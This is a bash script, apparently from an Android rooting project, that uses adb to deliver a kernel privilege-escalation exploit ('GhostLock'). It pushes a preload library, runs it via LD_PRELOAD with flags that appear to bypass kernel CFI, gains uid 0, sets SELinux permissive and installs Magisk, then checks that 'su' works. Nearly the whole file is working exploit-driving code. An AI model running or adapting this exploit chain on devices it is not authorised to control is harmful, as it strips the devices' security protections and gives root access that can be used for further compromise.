#!/bin/bash
# 40-root-magisk.sh — GhostLock -> uid 0 -> SELinux permissive -> Magisk v31.1
#
# usage: 40-root-magisk.sh [MAGISK_APK] [PRELOAD_SO]
#   env: ANDROID_SERIAL (required when more than one device is attached)
#        PKG_DIR (default /data/local/tmp/pkg)
#
# Requires preload.so built from ../exploit (make NDK=...) and a Magisk v31.1 APK.
# On success "magisk64 -v" and "su -c id" work. The state is lost on reboot.
set -u
HERE=$(cd "$(dirname "$0")/.." && pwd)
APK=${1:-$HOME/Magisk-v31.1.apk}
PRELOAD=${2:-$HERE/exploit/preload.so}
PKG=${PKG_DIR:-/data/local/tmp/pkg}
TAG=${TAG:-groot}
LOG=/data/local/tmp/$TAG.log

die() { echo "[!] $*" >&2; exit 1; }
command -v adb >/dev/null || die "adb not found"

if [ -z "${ANDROID_SERIAL:-}" ]; then
  mapfile -t _devs < <(adb devices | awk 'NR>1 && $2=="device" {print $1}')
  [ "${#_devs[@]}" -eq 1 ] || die "set ANDROID_SERIAL (devices: ${_devs[*]:-none})"
  SER=${_devs[0]}
else
  SER=$ANDROID_SERIAL
fi

[ -f "$PRELOAD" ] || die "preload.so not found: $PRELOAD (build exploit/ first)"
[ -f "$APK" ] || die "Magisk APK not found: $APK"
adb devices | grep -q "$SER" || die "device $SER not connected"
echo "[*] device $SER -> $PRELOAD"

# 1) push preload
adb -s "$SER" push "$PRELOAD" /data/local/tmp/preload_cph1943.so >/dev/null || die "push preload failed"

# 2) extract Magisk arm64 binaries from the APK and push them
TMP=$(mktemp -d)
unzip -o -q -j "$APK" \
  'lib/arm64-v8a/libmagisk.so' 'lib/arm64-v8a/libmagiskpolicy.so' \
  'lib/arm64-v8a/libmagiskinit.so' 'lib/arm64-v8a/libmagiskboot.so' \
  'lib/arm64-v8a/libbusybox.so' -d "$TMP" || die "unzip Magisk APK failed"
mv "$TMP/libmagisk.so"       "$TMP/magisk"
mv "$TMP/libmagiskpolicy.so" "$TMP/magiskpolicy"
mv "$TMP/libmagiskinit.so"   "$TMP/magiskinit"
mv "$TMP/libmagiskboot.so"   "$TMP/magiskboot"
mv "$TMP/libbusybox.so"      "$TMP/busybox"
adb -s "$SER" shell "mkdir -p $PKG"
for f in magisk magiskpolicy magiskinit magiskboot busybox; do
  adb -s "$SER" push "$TMP/$f" "$PKG/$f" >/dev/null || die "push $f failed"
done
rm -rf "$TMP"
echo "[*] Magisk binaries staged in $PKG"

# 3) run the exploit (one punch per boot)
PID=$(adb -s "$SER" shell pidof adbd | tr -d '\r')
[ -n "$PID" ] || die "adbd pid not found"
adb -s "$SER" shell "cd /data/local/tmp && rm -f $TAG.log && (setsid sh -c \"env LD_PRELOAD=./preload_cph1943.so KCFI_UNLOCK_CHAIN=early KCFI_MAX_ATTEMPTS=1 KCFI_FOPS_RW=file KCFI_WRITE_ROOT=1 KCFI_HOLD_FOREVER=1 KCFI_G29=1 KCFI_SID_PID=$PID id > $TAG.log 2>&1; echo EXIT=\\\$? >> $TAG.log\" </dev/null >/dev/null 2>&1 &)"
echo "[*] exploit launched (adbd=$PID), waiting for DONE ..."
OK=0
for i in $(seq 1 45); do
  sleep 2
  if ! adb devices | grep -q "$SER"; then echo "[!] device disconnected (reboot?) at t=$((i*2))s"; break; fi
  if adb -s "$SER" shell "grep -aq 'cfi wr: DONE' /data/local/tmp/$TAG.log 2>/dev/null" 2>/dev/null; then OK=1; break; fi
done
if [ $OK != 1 ]; then
  echo "[!] not DONE. tail:"
  adb -s "$SER" shell "grep -a . /data/local/tmp/$TAG.log 2>/dev/null | tail -3" | tr -d '\r'
  echo "[!] reboot the device and run this script again (1 punch per boot)"
  exit 1
fi
echo "[+] DONE. log: /data/local/tmp/$TAG.log"

# 4) verify
echo "--- magisk64 -v"
adb -s "$SER" shell 'magisk64 -v; echo rc=$?'
echo "--- su -c id"
adb -s "$SER" shell 'su -c id; echo rc=$?'
echo "--- su -c write test"
adb -s "$SER" shell 'su -c "echo ok > /data/local/tmp/su_ok.txt; ls -l /data/local/tmp/su_ok.txt"'
